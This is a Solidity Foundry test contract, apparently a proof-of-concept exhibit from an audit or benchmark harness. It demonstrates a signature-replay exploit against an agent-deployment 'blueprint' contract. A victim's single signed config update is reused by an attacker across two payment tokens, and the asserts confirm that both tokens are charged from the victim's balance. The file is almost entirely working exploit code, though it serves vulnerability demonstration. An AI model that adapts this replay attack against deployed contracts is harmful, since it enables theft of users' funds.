// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);
        MockERC20 token2 = new MockERC20();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(token2));

        address token1 = address(mockToken);
        _setupPayments(token1, address(token2));
        _fundAndApprove(alice, token1, address(token2));

        bytes32 pid = keccak256("exploit-project");
        bytes32 req = _createAndPickup(alice, bob, pid, token1);
        string memory cfg = "updated-config";
        bytes memory sig = _signUpdate(pid, cfg);

        _attackAndAssert(alice, bob, token1, address(token2), pid, req, cfg, sig);
    }

    function _setupPayments(address token1, address token2) private {
        blueprint.addPaymentAddress(token1);
        blueprint.addPaymentAddress(token2);
        blueprint.setUpdateCreateAgentTokenCost(token1, 100e18);
        blueprint.setUpdateCreateAgentTokenCost(token2, 100e18);
    }

    function _fundAndApprove(address alice, address token1, address token2) private {
        MockERC20(token1).mint(alice, 1000e18);
        MockERC20(token2).mint(alice, 1000e18);

        vm.startPrank(alice);
        MockERC20(token1).approve(address(blueprint), type(uint256).max);
        MockERC20(token2).approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _createAndPickup(address alice, address bob, bytes32 pid, address token1)
        private
        returns (bytes32 requestID)
    {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", token1);

        vm.prank(bob);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _signUpdate(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function _attackAndAssert(
        address alice,
        address bob,
        address token1,
        address token2,
        bytes32 pid,
        bytes32 req,
        string memory cfg,
        bytes memory sig
    ) private {
        address fee = blueprint.feeCollectionWalletAddress();

        uint256 a1 = MockERC20(token1).balanceOf(alice);
        uint256 a2 = MockERC20(token2).balanceOf(alice);
        uint256 f1 = MockERC20(token1).balanceOf(fee);
        uint256 f2 = MockERC20(token2).balanceOf(fee);

        vm.startPrank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(token1, pid, req, cfg, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(token2, pid, req, cfg, sig);
        vm.stopPrank();

        assertEq(MockERC20(token1).balanceOf(alice), a1 - 100e18, "token1 not drained");
        assertEq(MockERC20(token2).balanceOf(alice), a2 - 100e18, "token2 not drained");
        assertEq(MockERC20(token1).balanceOf(fee), f1 + 100e18, "fee1 not received");
        assertEq(MockERC20(token2).balanceOf(fee), f2 + 100e18, "fee2 not received");
    }
}
